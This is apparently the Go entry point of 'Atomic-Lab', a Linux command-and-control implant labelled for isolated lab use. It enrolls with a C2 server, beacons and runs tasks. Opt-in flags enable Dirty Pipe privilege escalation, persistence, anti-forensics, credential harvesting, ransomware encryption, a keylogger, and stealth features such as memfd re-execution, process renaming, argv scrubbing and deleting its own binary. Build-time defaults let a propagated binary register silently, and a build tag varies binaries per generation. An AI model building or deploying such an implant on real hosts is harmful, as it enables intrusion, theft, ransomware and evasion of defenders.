// Command agent is the Atomic-Lab Linux agent. It registers with the C2 over
// TLS using an enrollment token, sends heartbeats, executes tasks and
// reconnects with exponential backoff. For isolated lab use only.
package main

import (
	"context"
	cryptorand "crypto/rand"
	"encoding/hex"
	"flag"
	"fmt"
	"log/slog"
	"os"
	"os/signal"
	"runtime"
	"strings"
	"syscall"
	"time"

	"atomic-lab/internal/agent"
	"atomic-lab/internal/stealth"
)

// Build-time bootstrap defaults. They can be injected with:
//
//	go build -ldflags "-X main.defaultC2=192.168.56.10:1995 -X main.defaultEnrollID=enr_... -X main.defaultEnrollToken=... -X main.defaultPin=<spki_pin_hex>" ./cmd/agent
//
// so a binary delivered as a bare `nohup <path>` (propagation artifact
// delivery) can register with the C2 without command-line arguments or env.
var (
	defaultC2               string
	defaultEnrollID         string
	defaultEnrollToken      string
	defaultPin              string
	defaultRendezvousFile   string
	defaultRendezvousPubKey string

	// buildTag is a non-functional per-build marker. The evolution variant
	// factory sets it with -X so two generations do not share identical
	// binaries; runtime.KeepAlive below keeps the value in the image.
	buildTag             string
	defaultVersion       string
	defaultAgentIDPrefix string
	defaultHeartbeat     string
	defaultLogLevel      string
)

func randomAgentIDSuffix() string {
	var b [4]byte
	if _, err := cryptorand.Read(b[:]); err != nil {
		return fmt.Sprintf("%x", time.Now().UnixNano())
	}
	return hex.EncodeToString(b[:])
}

func envOr(key, def string) string {
	if v := os.Getenv(key); v != "" {
		return v
	}
	return def
}

func splitCSV(s string) []string {
	var out []string
	for _, p := range strings.Split(s, ",") {
		if p = strings.TrimSpace(p); p != "" {
			out = append(out, p)
		}
	}
	return out
}

func envBool(key string) bool {
	v := os.Getenv(key)
	return v == "1" || v == "true" || v == "TRUE" || v == "yes" || v == "YES"
}

func main() {
	runtime.KeepAlive(buildTag)
	versionDefault := agent.Version
	if defaultVersion != "" {
		versionDefault = defaultVersion
	}
	logLevelDefault := "info"
	if defaultLogLevel != "" {
		logLevelDefault = defaultLogLevel
	}
	var heartbeatDefault time.Duration
	if defaultHeartbeat != "" {
		d, err := time.ParseDuration(defaultHeartbeat)
		if err != nil || d < 0 {
			fmt.Fprintln(os.Stderr, "invalid build-time heartbeat default")
			os.Exit(2)
		}
		heartbeatDefault = d
	}
	agentIDDefault := envOr("ATOMIC_AGENT_ID", "")
	if agentIDDefault == "" && defaultAgentIDPrefix != "" {
		agentIDDefault = defaultAgentIDPrefix + randomAgentIDSuffix()
	}
	c2 := flag.String("c2", envOr("ATOMIC_C2", defaultC2), "C2 agent gateway address host:port (env ATOMIC_C2; build-time defaultC2)")
	enrollID := flag.String("enroll-id", envOr("ATOMIC_ENROLL_ID", defaultEnrollID), "enrollment id enr_... (env ATOMIC_ENROLL_ID; build-time defaultEnrollID)")
	enrollToken := flag.String("enroll-token", envOr("ATOMIC_ENROLL_TOKEN", defaultEnrollToken), "enrollment token secret (env ATOMIC_ENROLL_TOKEN; build-time defaultEnrollToken)")
	pin := flag.String("pin", envOr("ATOMIC_SERVER_PIN", defaultPin), "hex SHA-256 SPKI pin of the C2 TLS certificate (env ATOMIC_SERVER_PIN; build-time defaultPin)")
	agentID := flag.String("agent-id", agentIDDefault, "agent id (default random; build-time defaultAgentIDPrefix adds a random suffix)")
	rendezvousFile := flag.String("rendezvous-file", envOr("ATOMIC_RENDEZVOUS_FILE", defaultRendezvousFile), "path to ed25519-signed C2 endpoint bundle (env ATOMIC_RENDEZVOUS_FILE; enables multi-endpoint failover)")
	rendezvousPub := flag.String("rendezvous-pubkey", envOr("ATOMIC_RENDEZVOUS_PUBKEY", defaultRendezvousPubKey), "hex ed25519 public key verifying the rendezvous bundle (env ATOMIC_RENDEZVOUS_PUBKEY)")
	heartbeat := flag.Duration("heartbeat", heartbeatDefault, "heartbeat interval override (0 = server value; build-time defaultHeartbeat)")
	version := flag.String("version", versionDefault, "agent version string")
	logLevel := flag.String("log-level", logLevelDefault, "debug|info|warn|error")
	enablePrivescRun := flag.Bool("enable-privesc-run", envBool("ATOMIC_ENABLE_PRIVESC_RUN"), "lab-only: enable local_privesc_run (built-in Dirty Pipe harness and external PrivescHarnessDir harnesses); default false")
	privescHarnessDir := flag.String("privesc-harness-dir", envOr("ATOMIC_PRIVESC_HARNESS_DIR", ""), "directory of operator-supplied lab harnesses named <CVE> (env ATOMIC_PRIVESC_HARNESS_DIR)")
	updatePub := flag.String("update-pub", envOr("ATOMIC_UPDATE_PUB", ""), "hex Ed25519 public key for signed update/artifact verification (env ATOMIC_UPDATE_PUB)")
	updateStagingDir := flag.String("update-staging-dir", envOr("ATOMIC_UPDATE_STAGING_DIR", ""), "staging directory for verified update files (env ATOMIC_UPDATE_STAGING_DIR)")
	enablePostExploit := flag.Bool("enable-post-exploit", envBool("ATOMIC_ENABLE_POST_EXPLOIT"), "lab-only: enable post-exploitation tasks: persistence, evasion/anti-forensics, credential harvesting, ransomware simulation, keylogger and stress vectors (env ATOMIC_ENABLE_POST_EXPLOIT=1); default false")
	ransomKeyDir := flag.String("ransom-key-dir", envOr("ATOMIC_RANSOM_KEY_DIR", ""), "directory where ransom_encrypt stores generated RSA private keys for recovery (env ATOMIC_RANSOM_KEY_DIR)")
	postExploitRoots := flag.String("post-exploit-roots", envOr("ATOMIC_POST_EXPLOIT_ROOTS", ""), "comma-separated root directories destructive post-exploit tasks may touch (env ATOMIC_POST_EXPLOIT_ROOTS); default: OS temp directory")
	stealthMode := flag.Bool("stealth", envBool("ATOMIC_STEALTH"), "lab-only Linux userland stealth: re-exec self from memfd, set process name/non-dumpable and scrub argv (env ATOMIC_STEALTH=1); default false; disposable VM only")
	stealthUnlink := flag.Bool("stealth-unlink", envBool("ATOMIC_STEALTH_UNLINK"), "with -stealth: unlink the original disk image only after confirmed memfd re-exec (env ATOMIC_STEALTH_UNLINK=1); destructive, snapshot VM first")
	stealthName := flag.String("stealth-name", envOr("ATOMIC_STEALTH_NAME", stealth.DefaultProcessName), "with -stealth: Linux comm name, max 15 bytes (env ATOMIC_STEALTH_NAME)")
	flag.Parse()

	if *stealthUnlink && !*stealthMode {
		fmt.Fprintln(os.Stderr, "agent: -stealth-unlink requires -stealth")
		os.Exit(2)
	}
	if *stealthMode {
		if err := stealth.ReexecIfNeeded(stealth.ReexecOptions{MemfdName: *stealthName}); err != nil {
			// Re-exec failed before touching the original disk image. On
			// non-Linux platforms this is the fail-closed unsupported path.
			fmt.Fprintln(os.Stderr, "agent: stealth re-exec unavailable:", err)
			os.Exit(2)
		}
		// The memfd stage overwrites original argv bytes after agent.New.
		// Detach every string flag so C2/enrollment/pin values do not alias
		// memory that will be scrubbed.
		cloneAgentStringFlags(c2, enrollID, enrollToken, pin, agentID, rendezvousFile, rendezvousPub,
			version, logLevel, privescHarnessDir, updatePub, updateStagingDir, ransomKeyDir, postExploitRoots, stealthName)
	}

	level := slog.LevelInfo
	switch *logLevel {
	case "debug":
		level = slog.LevelDebug
	case "warn":
		level = slog.LevelWarn
	case "error":
		level = slog.LevelError
	}
	logger := slog.New(slog.NewTextHandler(os.Stderr, &slog.HandlerOptions{Level: level})).With("component", "agent")
	a, err := agent.New(agent.Config{
		C2Addr: *c2, EnrollID: *enrollID, EnrollToken: *enrollToken, ServerPinSHA256: *pin,
		RendezvousFile: *rendezvousFile, RendezvousPublicKeyHex: *rendezvousPub,
		AgentID: *agentID, Arch: runtime.GOARCH, OS: runtime.GOOS, Version: *version,
		HeartbeatInterval: *heartbeat, Logger: logger,
		EnablePrivescRun: *enablePrivescRun, PrivescHarnessDir: *privescHarnessDir,
		UpdatePublicKeyHex: *updatePub, UpdateStagingDir: *updateStagingDir,
		EnablePostExploit: *enablePostExploit, RansomKeyDir: *ransomKeyDir,
		PostExploitRoots: splitCSV(*postExploitRoots),
	})
	if err != nil {
		logger.Error("invalid agent config", "err", err)
		os.Exit(2)
	}
	if *stealthMode && stealth.Active() {
		// Harden only after the agent has copied all configuration. An opt-in
		// unlink that is not permitted leaves the original image in place and
		// is reported as a warning; it does not prevent startup.
		if err := stealth.ApplyRuntime(stealth.RuntimeOptions{
			ProcessName:    *stealthName,
			UnlinkOriginal: *stealthUnlink,
		}); err != nil {
			logger.Warn("stealth runtime hardening incomplete", "err", err)
		}
	}
	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()
	logger.Info("agent starting", "c2", *c2, "rendezvous_file", *rendezvousFile, "arch", runtime.GOARCH, "version", *version, "heartbeat_override", heartbeat.String(), "post_exploit", *enablePostExploit)
	if err := a.Run(ctx); err != nil {
		logger.Error("agent exited with error", "err", err)
		os.Exit(1)
	}
	logger.Info("agent stopped")
}

// cloneAgentStringFlags detaches string flag values from original argv memory
// before the stealth stage overwrites that memory in place.
func cloneAgentStringFlags(ptrs ...*string) {
	for _, p := range ptrs {
		*p = strings.Clone(*p)
	}
}
